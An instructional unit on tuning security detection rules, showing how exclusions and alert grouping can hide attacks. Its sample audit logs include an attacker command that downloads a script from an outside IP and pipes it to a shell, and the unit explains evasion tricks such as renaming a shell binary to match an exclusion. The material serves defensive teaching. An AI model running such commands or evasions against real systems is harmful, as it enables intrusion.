## Tuning Without Going Blind

### Advance Organizer

You are in Chapter 6, on alert fatigue: what happens when a rule produces more alerts than people can read. This unit is about shrinking that pile without silently throwing away attacks.

Two refreshers:

- **Bounding false positives (ch06.it05):** zero false alerts across $n$ independent, representative benign cases still allows a false positive rate of up to about $3/n$ (95% upper bound).
- **Evasion mutations (ch05.it07):** you change an attack's incidental details, keep its goal, and check whether the rule still fires.

This unit adds three ideas:

| Term | Plain meaning |
| --- | --- |
| **Scoped exclusion** | A "do not alert" clause that requires several facts at once, describing one known harmless behaviour |
| **Alert grouping per entity** | Collecting related matches (same host, same program) into one alert |
| **Exclusion as a hiding place** | Whatever your exclusion ignores, an attacker who can imitate it may do unseen |

> [!question] Entry Prediction  
> A rule alerts whenever a background service runs `curl` (a command that fetches web addresses). It matches 2,880 harmless checks a day from a monitoring agent called `monagent`, 12 other harmless runs, and 3 attacker runs.
>
> A teammate adds "ignore it if the parent process is named `monagent`." Write down (1) the new daily count and (2) one thing an attacker could do to be ignored too.

> [!check]- Answer & Why  
> Simple subtraction gives $12 + 3 = 15$. But a process name is only a label. An attacker can copy a shell to a file called `monagent` and launch `curl` from it. All 3 attacker runs are then ignored, and the count becomes 12. The lower number is the worse result.

### Concrete Case: One Noisy Rule

The rule, called **R**, is: the program is `/usr/bin/curl` **and** the login ID `auid` is unset (`4294967295`), meaning no human login started this chain of processes.

These records are trimmed to the fields that matter. First, a harmless health check (a small request confirming that a service is alive) to `127.0.0.1`, which is the machine talking to itself:

```text
# Parent: recorded when the agent started
SYSCALL ppid=1   pid=901  uid=998 comm="monagent" exe="/opt/monagent/bin/monagent"

# Child: host web-07, 01:50:02 UTC
SYSCALL ppid=901 pid=7702 uid=998 auid=4294967295 comm="curl" exe="/usr/bin/curl"
EXECVE  a0="/usr/bin/curl" a1="-s" a2="http://127.0.0.1:8080/health"
```

Next, the same host under attack. PID 2210 is the web application, which the attacker has already taken over.

```text
# 01:52:40 UTC: a shell copied to a new file name
SYSCALL ppid=2210 pid=7731 uid=33 auid=4294967295 comm="monagent" exe="/tmp/.x/monagent"
EXECVE  a0="/tmp/.x/monagent" a1="-c" a2="/usr/bin/curl -s https://203.0.113.50/k | /bin/sh"
        (a2 is hex-encoded in the raw log; shown decoded)

# 01:52:41 UTC: its child
SYSCALL ppid=7731 pid=7732 uid=33 auid=4294967295 comm="curl" exe="/usr/bin/curl"
EXECVE  a0="/usr/bin/curl" a1="-s" a2="https://203.0.113.50/k"

# Outbound network flow from web-07
01:52:41Z dst=203.0.113.50:443 sni=- bytes_out=640 bytes_in=48210
```

The content is encrypted, and there is no server name (SNI) because the attacker connected to a bare IP address. The process records carry the story: download something, then feed it to a shell. The file hash of `/tmp/.x/monagent` matches `/usr/bin/dash`, the system shell, although its name says otherwise.

### The Daily Pile

| Source of matches | Events per day |
| --- | --- |
| Health checks: 20 web hosts × 144 each | 2,880 |
| Package-check script: 6 hosts × 2 each | 12 |
| Attacker on web-07 (today only) | 3 |
| **Total** | **2,895** |

If the team can investigate 50 alerts a day, the backlog grows by $2{,}895 - 50 = 2{,}845$ every day. Precision is $3/2895$, about 0.1%. The three real events are technically detected and practically invisible.

### From Records to Structure

```mermaid
flowchart TD
    A["Events"] --> R{"Matches rule R?"}
    R -- no --> N["No alert"]
    R -- yes --> E{"Matches exclusion E?"}
    E -- yes --> H["Silenced: the hiding place"]
    E -- no --> G["Group by entity key"]
    G -- "good key" --> S["Attack stands out"]
    G -- "bad key" --> B["Attack buried among noise"]
```

The tuned rule is "R and not E." So the events you newly stop seeing are exactly:

$$
\text{newly silenced} = R \land E
$$

**The invariant:** every exclusion creates a blind spot, and its safety depends on **what an attacker must do to get inside it**. The amount of noise removed tells you nothing about that.

| Condition in the exclusion | What an attacker needs in order to match it |
| --- | --- |
| `comm` (short process name, up to 15 characters) | A renamed file; the process can also rewrite it |
| Command line *contains* some text | To add that text anywhere in the arguments |
| Command line equals an exact argument list | To copy it, which mostly buys only the harmless behaviour |
| `exe` (program path reported by the kernel) | To replace that file, or to make the real program do their work |
| `uid` (account) | Control of that account |

### Worked Example: Three Exclusions

**Step 1: find the noise source.** Count matches by parent program and argument list. One combination accounts for 2,880 of 2,895. *Why:* you can only describe a harmless behaviour after you have seen exactly what it is.

**Step 2: draft candidates.**

- **E1:** parent `comm` is `monagent`.
- **E2:** parent `exe` is `/opt/monagent/bin/monagent`.
- **E3:** E2, plus `uid` 998, plus the exact argument list, plus the host is a web server.

*Why compare three:* all of them remove the 2,880 health checks, so volume cannot choose between them.

**Step 3: replay today's data.**

| Version | Alerts per day | Attack events caught |
| --- | --- | --- |
| R alone | 2,895 | 3 of 3, buried |
| R and not E1 | 12 | **0 of 3** |
| R and not E2 | 15 | 3 of 3 |
| R and not E3 | 15 | 3 of 3 |

E1 produces the smallest number because it deleted the attack.

**Step 4: mutate the attack.** E2 and E3 look identical so far. Now suppose the attacker gains root and edits the agent's configuration to add a "check" that runs `curl -s https://203.0.113.50/k`. The parent really is the agent, so E2 silences it. The arguments differ from the health check, so E3 still alerts. *Why this step:* replaying only the attack you already saw cannot show what a different one would slip through.

**Step 5: state what E3 still misses.** `curl` reads a settings file, `.curlrc`, in the account's home folder. An attacker who can write it can add a second web address while the command line stays unchanged. Two fixes help:

- Put `-q` first in the health check's arguments, which tells `curl` to skip that file. Update the exclusion to match.
- Add file-write watches on the agent's configuration and on that settings file.

### Worked Example: The Rule as Code

```yaml
rule: service_runs_curl
select:
  exe: /usr/bin/curl
  auid: unset
exclude:
  - name: monagent_health_check
    when:                        # ALL must be true
      host_group: web
      uid: 998
      parent.exe: /opt/monagent/bin/monagent
      argv: ["/usr/bin/curl", "-s", "http://127.0.0.1:8080/health"]   # exact
    owner: platform-team
    reason: agent health check
    review_by: 2027-03-31
```

Find the parent record using the stable process key (PID plus start time). **If the parent record is missing, do not exclude.** A lost record should cause an extra alert, never silence.

Ship the change through version-controlled review, with two replay tests: the health check stays quiet, and the edited-configuration attack still fires. Run it in shadow mode first.

If the team changes the health-check address, the exclusion stops matching and the noise returns. That is the right way to fail, because you will notice.

### Worked Example: Grouping

Grouping deletes no events. It changes **what a person notices**. Here it is applied to all 2,895 events, using a 24-hour correlation window:

| Grouping key | Alerts per day | Where the attack lands |
| --- | --- | --- |
| host | 20 | Inside web-07's alert, 3 among 147 events |
| host + parent `comm` | 26 | Same burial, because the names match |
| host + parent `exe` | 27 | Its own alert with 3 events |
| host + parent `exe` + arguments | 29 | Three alerts, one per address (`/k`, `/k2`, `/k3`) |

The third key is a good choice here. Adding arguments to the key separates more, but an attacker using 500 different addresses would create 500 alerts.

Grouping can still hide things. Suppose the first event sends a notification and later ones are appended silently. An attacker who arrives after the analyst has dismissed the alert is effectively suppressed. Therefore:

- Notify again when a new argument list appears in a group.
- Show the distinct argument lists with their counts, not only a total.
- Never append new events to a closed alert without reopening it.

With E3 **and** grouping, there are 7 alerts a day: 6 for the package script and 1 for the attack. Precision per alert is $1/7$, about 14%. Per event after E3 it was $3/15 = 20\%$. Nothing got worse; the unit being counted changed, so always say which one you mean.

### Faded Practice: The Package Script

```text
SYSCALL ppid=1    pid=5120 uid=0 comm="pkg-check.sh" exe="/usr/bin/dash"
EXECVE  a0="/bin/sh" a1="/usr/local/sbin/pkg-check.sh"

SYSCALL ppid=5120 pid=5121 uid=0 comm="curl" exe="/usr/bin/curl"
EXECVE  a0="curl" a1="-sS" a2="https://mirror.example.internal/index"
```

A script runs *inside* a shell, so `exe` shows the shell. PID 1 is the system's service manager, which starts background jobs.

> [!question] Your Turn  
> A teammate proposes excluding `parent.exe = /usr/bin/dash`.
>
> 1. What does that silence?
> 2. Fill in the blanks:
>
> 
>
```yaml
when:
  host_group: package_hosts
  parent.exe: /usr/bin/dash
  uid: ____
  argv: ____
  parent.argv: ____
```
>
> 3. Would adding `parent.ppid: 1` make it much stronger?

> [!check]- Answer & Why
>
> 1. Every service-started `curl` whose parent is the system shell, on every host in the rule. That includes a taken-over web application that uses the ordinary shell without bothering to rename anything.
> 2. `uid: 0`, `argv: ["curl", "-sS", "https://mirror.example.internal/index"]`, and `parent.argv: ["/bin/sh", "/usr/local/sbin/pkg-check.sh"]`. *Why:* the shell's path says which interpreter ran. Its arguments say which script it ran. The child's arguments limit what was fetched.
> 3. No. When a process's parent exits, the orphan is reparented, commonly to PID 1, so an attacker can arrange this cheaply.
>
> **Residual:** someone with root could edit the script or `curl`'s settings so that extra work happens with identical recorded arguments. Watch those files for writes.

### Misconception Repair

**"Excluding a noisy process name is a safe fix."**

It is unsafe for three reasons:

1. **The name is self-reported.** E1 was defeated by choosing a file name.
2. **Even a genuine program can be misused.** E2 trusted the real agent, which runs whatever its configuration says.
3. **A falling alert count looks like success.** E1 produced the best count and caught nothing.

Compare this with blocklists. A hash or IP blocklist misses an attacker who **changes** a value. A broad exclusion misses an attacker who **copies** one. Neither offers lasting protection when the value is cheap to control.

A replay showing few false alerts also says nothing about the blind spot. Measure false positives on benign data you did **not** use to write the exclusion, and test the blind spot separately with mutations.

### Exit Check (Production & Transfer)

Now a cloud case. A **role** is a set of permissions that an identity can temporarily take on. An **ARN** is AWS's full name for a resource. **CI** is the automated system that builds and deploys code.

A rule alerts on every successful takeover (`AssumeRole`) of the powerful `prod-admin` role. CI does this 300 times a day.

```text
00:01:09Z AssumeRole -> role/prod-admin
  caller: assumed-role/ci-runner/job-4812   (issuer: role/ci-runner)
  sourceIPAddress: 198.51.100.10            (the CI system's fixed outbound address)
  roleSessionName: ci-deploy

03:12:44Z AssumeRole -> role/prod-admin
  caller: user/dev-lee                      (a person's long-term access key)
  sourceIPAddress: 203.0.113.50
  roleSessionName: ci-deploy
```

> [!question] Explain, Then Apply  
> Proposal A excludes `roleSessionName = "ci-deploy"`. Proposal B excludes nothing, groups by target role over 24 hours, and notifies only when a group opens.
>
> 1. What happens to the 03:12 event under each, and why?
> 2. Write a scoped exclusion.
> 3. Name its blind spot and one compensating detection.

> [!check]- Answer & Why
>
> 1. **A silences it.** The caller chooses the session name, so it is as self-reported as `comm`. **B records it but notifies no one.** The 00:01 event already opened the only `prod-admin` group, so the 03:12 event is appended quietly.
> 2. Exclude only when **all** of these hold: the caller is an assumed role whose issuer is the full ARN of `ci-runner`; the target is the full ARN of `prod-admin`; the source address is `198.51.100.10`; and the call succeeded. Leave the session name out as evidence of safety. Failed attempts should be handled by their own detection, since this rule selects only successes.
> 3. **Blind spot:** anyone who can run code inside a CI job, for example through a malicious change to the build script, looks exactly like CI. **Compensating detections:** alert on changes to build definitions, and follow the issued temporary key to alert if it is used from an address other than the CI system's.
>
> If you also group, key on target role, caller issuer and source address, and notify on any new combination.

### Retention Anchors

**Core primitives**

- A scoped exclusion describes one harmless behaviour using several facts that must all be true.
- Grouping combines events into one alert per entity key.
- A blind spot is the set of events that match both the rule and the exclusion.

**Causal edges**

- Broader exclusion → less noise **and** a larger hiding place.
- Easily faked condition → cheap evasion.
- Coarse grouping key → attacks buried among harmless events.
- Very fine grouping key → alert floods.

**Boundary conditions**

- An exact argument match does not cover settings files or environment variables that change what a program does.
- A missing parent record means "alert," not "exclude."
- A lower alert count is evidence about workload, not about detection. Always replay the attack **and** a mutation of it.
